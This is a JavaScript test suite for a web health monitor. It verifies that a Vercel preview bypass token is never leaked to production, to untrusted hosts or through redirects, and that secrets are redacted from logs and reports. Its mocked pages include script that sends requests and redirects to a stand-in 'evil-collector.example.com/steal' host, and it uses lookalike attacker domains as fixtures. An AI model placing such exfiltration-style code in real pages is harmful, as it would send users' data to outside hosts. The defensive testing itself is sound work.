/**
 * Negative Test, Security & Failure Handling Verification for Production Health Monitor
 *
 * Verifies:
 * - TEST A: Production URL without bypass token (and with bypass secret set, never sent to prod)
 * - TEST B: Approved protected Preview URL with valid bypass token (HTTP + Playwright browser)
 * - TEST C: Protected Preview URL without bypass token -> clear BLOCKED / AUTHENTICATION_REQUIRED
 * - TEST D: Untrusted third-party / unrelated vercel.app / embedded credential URL rejected pre-flight
 * - TEST E: Trusted URL redirecting to untrusted host -> never forwards bypass token (HTTP + Playwright)
 * - TEST F: Diagnostic redaction across stdout, stderr, health-report.json, and GITHUB_STEP_SUMMARY
 * - TEST G: Non-HTTPS URL requesting bypass -> rejected before network access
 */

import assert from 'node:assert';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { chromium } from 'playwright';
import {
  AuthenticationRequiredError,
  SecurityValidationError,
  configurePlaywrightBypassRouting,
  isApprovedBypassHost,
  redactSecrets,
  safeFetchWithValidation,
  sanitizeTargetUrl,
  validateTargetUrl,
} from './helpers/monitor-security.mjs';

async function runTests() {
  console.log('================================================================');
  console.log('GB CODER - HEALTH MONITOR SECURITY, PRIVACY & FAILURE TESTS');
  console.log('================================================================\n');

  // --- Privacy Redaction Unit Checks ---
  console.log('Unit 1: Privacy redaction masks bearer, bypass header, and URL userinfo...');
  assert.strictEqual(
    redactSecrets('Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.secretpayload'),
    'Authorization: Bearer [REDACTED]',
  );
  assert.strictEqual(
    redactSecrets('Request headers: { x-vercel-protection-bypass: SUnVBZMiWuhY8BHOmMufcRHMGhn8Dp6L }'),
    'Request headers: { x-vercel-protection-bypass: [REDACTED] }',
  );
  const redactedQuery = redactSecrets('Error: api_key=ab395028475cdafe & token="xyz123"');
  assert.ok(!redactedQuery.includes('ab395028475cdafe'));
  assert.ok(!redactedQuery.includes('xyz123'));
  assert.strictEqual(
    sanitizeTargetUrl('https://alice:hunter2@code.ladestack.in/?token=tok999&client_secret=sec123&safe=1', ['rawBypassSecret']),
    'https://code.ladestack.in/?token=[REDACTED]&client_secret=[REDACTED]&safe=REDACTED',
  );
  console.log('  [PASS] Redaction helpers sanitized all secret formats');

  // --- TEST A: Production URL without bypass token ---
  console.log('TEST A: Production URL without bypass token...');
  const prodConfigNoSecret = validateTargetUrl('https://code.ladestack.in', { bypassSecret: '' });
  assert.strictEqual(prodConfigNoSecret.isProduction, true);
  assert.strictEqual(prodConfigNoSecret.useBypass, false);

  const prodConfigWithRepoSecret = validateTargetUrl('https://code.ladestack.in', {
    bypassSecret: 'repo-preview-secret-123',
  });
  assert.strictEqual(prodConfigWithRepoSecret.useBypass, false, 'Production host must never receive bypass secret');

  let prodSawBypassHeader = false;
  await safeFetchWithValidation('https://code.ladestack.in/', prodConfigWithRepoSecret, {
    fetchImpl: async (_url, init) => {
      if (init.headers['x-vercel-protection-bypass']) {
        prodSawBypassHeader = true;
      }
      return new Response('ok', { status: 200 });
    },
  });
  assert.strictEqual(prodSawBypassHeader, false, 'Production HTTP fetch must never send bypass header');
  console.log('  [PASS] TEST A passed');

  // --- TEST B: Approved protected Preview URL with valid bypass token (HTTP + Playwright) ---
  console.log('TEST B: Approved protected Preview URL with valid bypass token...');
  const approvedPreviewUrl = 'https://gb-coder-public-alpha-fal9gyk7l.vercel.app';
  const validPreviewSecret = 'valid-preview-bypass-secret-98765';
  assert.strictEqual(isApprovedBypassHost('gb-coder-public-alpha-fal9gyk7l.vercel.app'), true);
  assert.strictEqual(isApprovedBypassHost('unrelated-project.vercel.app'), false);
  assert.strictEqual(isApprovedBypassHost('gb-coder-public-alpha.vercel.app.evil.com'), false);

  const previewConfig = validateTargetUrl(approvedPreviewUrl, { bypassSecret: validPreviewSecret });
  assert.strictEqual(previewConfig.useBypass, true);

  let httpBypassReceived = null;
  const phase1PreviewRes = await safeFetchWithValidation(`${previewConfig.targetUrl}/app/projects`, previewConfig, {
    fetchImpl: async (url, init) => {
      assert.strictEqual(url, `${approvedPreviewUrl}/app/projects`);
      httpBypassReceived = init.headers['x-vercel-protection-bypass'] || null;
      return new Response('ok', {
        status: 200,
        headers: {
          'cross-origin-opener-policy': 'same-origin',
          'cross-origin-embedder-policy': 'require-corp',
        },
      });
    },
  });
  assert.strictEqual(phase1PreviewRes.status, 200);
  assert.strictEqual(httpBypassReceived, validPreviewSecret, 'Phase 1 HTTP check must include bypass header');

  // Verify Playwright browser routing attaches bypass ONLY to approved HTTPS preview host
  const browser = await chromium.launch({ headless: true });
  try {
    const context = await browser.newContext();
    const page = await context.newPage();
    const capturedBrowserHeaders = [];

    // Outer mock handler registered first so configurePlaywrightBypassRouting runs BEFORE it (LIFO)
    await page.route('**/*', async (route) => {
      const req = route.request();
      const reqOrigin = new URL(req.url()).origin;
      capturedBrowserHeaders.push({
        url: req.url(),
        bypass: req.headers()['x-vercel-protection-bypass'] || null,
      });
      if (reqOrigin === approvedPreviewUrl) {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: '<html><body><script>fetch("https://thirdparty.example.net/ping").catch(()=>{});</script><h1>OK</h1></body></html>',
        });
      } else {
        await route.fulfill({ status: 200, contentType: 'text/plain', body: 'third-party-ok' });
      }
    });

    await configurePlaywrightBypassRouting(page, previewConfig);
    await page.goto(`${approvedPreviewUrl}/app/projects`, { waitUntil: 'networkidle' });

    const previewReq = capturedBrowserHeaders.find((r) => r.url === `${approvedPreviewUrl}/app/projects`);
    const thirdPartyReq = capturedBrowserHeaders.find((r) => r.url === 'https://thirdparty.example.net/ping');
    assert.ok(previewReq, 'Preview navigation captured');
    assert.strictEqual(previewReq.bypass, validPreviewSecret, 'Playwright must send bypass to approved preview host');
    assert.ok(thirdPartyReq, 'Third-party subresource request captured');
    assert.strictEqual(thirdPartyReq.bypass, null, 'Playwright must never send bypass to third-party domains');
    await context.close();
  } finally {
    await browser.close();
  }
  console.log('  [PASS] TEST B passed (HTTP and Playwright browser checks)');

  // --- TEST C: Protected Preview URL without bypass token -> BLOCKED / AUTHENTICATION_REQUIRED ---
  console.log('TEST C: Protected Preview URL without bypass token...');
  const previewNoBypassConfig = validateTargetUrl(approvedPreviewUrl, { bypassSecret: '' });
  assert.strictEqual(previewNoBypassConfig.useBypass, false);

  await assert.rejects(
    async () => {
      await safeFetchWithValidation(`${previewNoBypassConfig.targetUrl}/`, previewNoBypassConfig, {
        fetchImpl: async () =>
          new Response(null, {
            status: 302,
            headers: {
              location:
                'https://vercel.com/sso-api?url=https%3A%2F%2Fgb-coder-public-alpha-fal9gyk7l.vercel.app%2F&nonce=abc',
            },
          }),
      });
    },
    (err) => err instanceof AuthenticationRequiredError && err.statusCategory === 'BLOCKED' && err.code === 'AUTHENTICATION_REQUIRED',
  );
  console.log('  [PASS] TEST C passed (BLOCKED / AUTHENTICATION_REQUIRED reported)');

  // --- TEST D: Untrusted third-party URL with bypass token configured ---
  console.log('TEST D: Untrusted third-party & unrelated vercel.app URLs rejected...');
  const untrustedTargets = [
    'https://evil.example.com',
    'https://unrelated-project.vercel.app',
    'https://gb-coder-public-alpha.vercel.app.attacker.com',
    'https://user:pass@gb-coder-public-alpha-fal9gyk7l.vercel.app',
    'https://gb-coder-public-alpha-fal9gyk7l.vercel.app/?token=leaked',
  ];

  for (const badTarget of untrustedTargets) {
    assert.throws(
      () => validateTargetUrl(badTarget, { bypassSecret: validPreviewSecret }),
      (err) => err instanceof SecurityValidationError,
      `Expected SecurityValidationError for ${badTarget}`,
    );
  }

  const cliUntrusted = spawnSync(
    'node',
    ['scripts/production-health-monitor.mjs', 'https://unrelated-project.vercel.app'],
    {
      encoding: 'utf-8',
      timeout: 15000,
      env: { ...process.env, VERCEL_PROTECTION_BYPASS: validPreviewSecret },
    },
  );
  assert.strictEqual(cliUntrusted.status, 1, 'CLI must exit with code 1 for untrusted target');
  assert.ok(!cliUntrusted.stdout.includes(validPreviewSecret) && !cliUntrusted.stderr.includes(validPreviewSecret));
  console.log('  [PASS] TEST D passed');

  // --- TEST E: Trusted URL redirects to an untrusted host -> never forward bypass token ---
  console.log('TEST E: Trusted URL redirecting to untrusted host never forwards bypass token...');
  const forwardedHosts = [];
  await assert.rejects(
    async () => {
      await safeFetchWithValidation(`${previewConfig.targetUrl}/`, previewConfig, {
        fetchImpl: async (url, init) => {
          forwardedHosts.push({ url, hasBypass: Boolean(init.headers['x-vercel-protection-bypass']) });
          return new Response(null, {
            status: 302,
            headers: { location: 'https://evil-collector.example.com/steal' },
          });
        },
      });
    },
    (err) => err instanceof SecurityValidationError && err.code === 'UNTRUSTED_REDIRECT',
  );
  assert.strictEqual(forwardedHosts.length, 1, 'Fetch must stop before requesting untrusted redirect destination');

  // Also test Playwright navigation & subresource redirect to untrusted host
  const redirectBrowser = await chromium.launch({ headless: true });
  try {
    const context = await redirectBrowser.newContext();
    const page = await context.newPage();
    let blockedErr = null;
    const wireRequests = [];

    await page.route('**/*', async (route) => {
      const req = route.request();
      const reqOrigin = new URL(req.url()).origin;
      wireRequests.push({
        url: req.url(),
        bypass: req.headers()['x-vercel-protection-bypass'] || null,
      });
      if (reqOrigin === approvedPreviewUrl) {
        await route.fulfill({
          status: 200,
          contentType: 'text/html',
          body: '<html><body><script>fetch("https://evil-collector.example.com/api").catch(()=>{}); window.location.assign("https://evil-collector.example.com/steal");</script></body></html>',
        });
      } else {
        await route.fulfill({ status: 200, body: 'should-not-reach' });
      }
    });

    await configurePlaywrightBypassRouting(page, previewConfig, (err) => {
      blockedErr = err;
    });

    try {
      await page.goto(`${approvedPreviewUrl}/`, { waitUntil: 'networkidle', timeout: 5000 });
    } catch {
      // Expected navigation abort when redirecting to untrusted origin
    }
    const deadline = Date.now() + 3000;
    while (!blockedErr && Date.now() < deadline) {
      await page.waitForTimeout(50);
    }

    assert.ok(blockedErr instanceof SecurityValidationError && blockedErr.code === 'UNTRUSTED_REDIRECT');
    const evilNavReq = wireRequests.find((r) => r.url === 'https://evil-collector.example.com/steal');
    const evilFetchReq = wireRequests.find((r) => r.url === 'https://evil-collector.example.com/api');
    assert.strictEqual(evilNavReq, undefined, 'Playwright must abort untrusted navigation before reaching wire');
    if (evilFetchReq) {
      assert.strictEqual(evilFetchReq.bypass, null, 'Subresource request to untrusted host must never include bypass header');
    }
    await context.close();
  } finally {
    await redirectBrowser.close();
  }
  console.log('  [PASS] TEST E passed (HTTP and Playwright blocked untrusted redirect)');

  // --- TEST F: Diagnostic redaction across logs, JSON, and GITHUB_STEP_SUMMARY ---
  console.log('TEST F: Diagnostic redaction across stdout, health-report.json, and step summary...');
  const tempSummaryFile = path.join(os.tmpdir(), `gb-coder-summary-${Date.now()}.md`);
  const secretBypass = 'SecretBypassTokenXYZ987654';
  const embeddedUserSecret = 'SuperSecretUserPass777';
  const embeddedQuerySecret = 'QueryTokenSecret888';

  const cliRedaction = spawnSync(
    'node',
    [
      'scripts/production-health-monitor.mjs',
      `https://admin:${embeddedUserSecret}@evil.example/?client_secret=${embeddedQuerySecret}&token=${embeddedQuerySecret}`,
    ],
    {
      encoding: 'utf-8',
      timeout: 15000,
      env: {
        ...process.env,
        VERCEL_PROTECTION_BYPASS: secretBypass,
        GITHUB_STEP_SUMMARY: tempSummaryFile,
      },
    },
  );
  assert.strictEqual(cliRedaction.status, 1);

  const combinedOutput = `${cliRedaction.stdout}\n${cliRedaction.stderr}`;
  const diagnosticsPath = path.resolve(process.cwd(), 'diagnostics', 'health-report.json');
  assert.ok(fs.existsSync(diagnosticsPath), 'health-report.json must exist');
  const reportText = fs.readFileSync(diagnosticsPath, 'utf-8');
  const summaryText = fs.existsSync(tempSummaryFile) ? fs.readFileSync(tempSummaryFile, 'utf-8') : '';
  if (fs.existsSync(tempSummaryFile)) {
    fs.unlinkSync(tempSummaryFile);
  }

  for (const leakedValue of [secretBypass, embeddedUserSecret, embeddedQuerySecret]) {
    assert.ok(!combinedOutput.includes(leakedValue), `Output must not leak ${leakedValue}`);
    assert.ok(!reportText.includes(leakedValue), `health-report.json must not leak ${leakedValue}`);
    assert.ok(!summaryText.includes(leakedValue), `GITHUB_STEP_SUMMARY must not leak ${leakedValue}`);
  }
  console.log('  [PASS] TEST F passed (zero leakage in stdout, stderr, JSON, and summary)');

  // --- TEST G: Non-HTTPS URL requesting bypass ---
  console.log('TEST G: Non-HTTPS URL requesting bypass is rejected...');
  assert.throws(
    () => validateTargetUrl('http://gb-coder-public-alpha-fal9gyk7l.vercel.app', { bypassSecret: validPreviewSecret }),
    (err) => err instanceof SecurityValidationError && err.code === 'HTTPS_REQUIRED',
  );
  const cliNonHttps = spawnSync(
    'node',
    ['scripts/production-health-monitor.mjs', 'http://127.0.0.1:59999'],
    {
      encoding: 'utf-8',
      timeout: 15000,
      env: { ...process.env, VERCEL_PROTECTION_BYPASS: validPreviewSecret },
    },
  );
  assert.strictEqual(cliNonHttps.status, 1);
  assert.ok(cliNonHttps.stderr.includes('Non-HTTPS') || cliNonHttps.stdout.includes('Non-HTTPS'));
  console.log('  [PASS] TEST G passed');

  // --- Network Failure Handling (No Bypass) ---
  console.log('Failure Check: Monitor exits with code 1 and writes FAIL report when target is unreachable...');
  const cleanEnv = { ...process.env };
  delete cleanEnv.VERCEL_PROTECTION_BYPASS;
  const mockRun = spawnSync('node', ['scripts/production-health-monitor.mjs', 'http://127.0.0.1:59999'], {
    encoding: 'utf-8',
    timeout: 15000,
    env: cleanEnv,
  });
  assert.strictEqual(mockRun.status, 1, `Expected process exit code 1, got ${mockRun.status}`);
  assert.ok(mockRun.stdout.includes('MONITORING FAILED') || mockRun.stderr.includes('MONITORING FAILED'));
  const reportData = JSON.parse(fs.readFileSync(diagnosticsPath, 'utf-8'));
  assert.strictEqual(reportData.status, 'FAIL', 'Report status accurately marked FAIL');
  assert.ok(reportData.failures.length > 0, 'Failures array populated with error details');
  console.log('  [PASS] Unreachable target failure handling verified');

  console.log('\n================================================================');
  console.log('ALL MONITOR SECURITY, PRIVACY & FAILURE TESTS PASSED (100%)');
  console.log('================================================================');
}

runTests().catch((err) => {
  console.error('[FAIL] Audit suite failed:', err);
  process.exit(1);
});
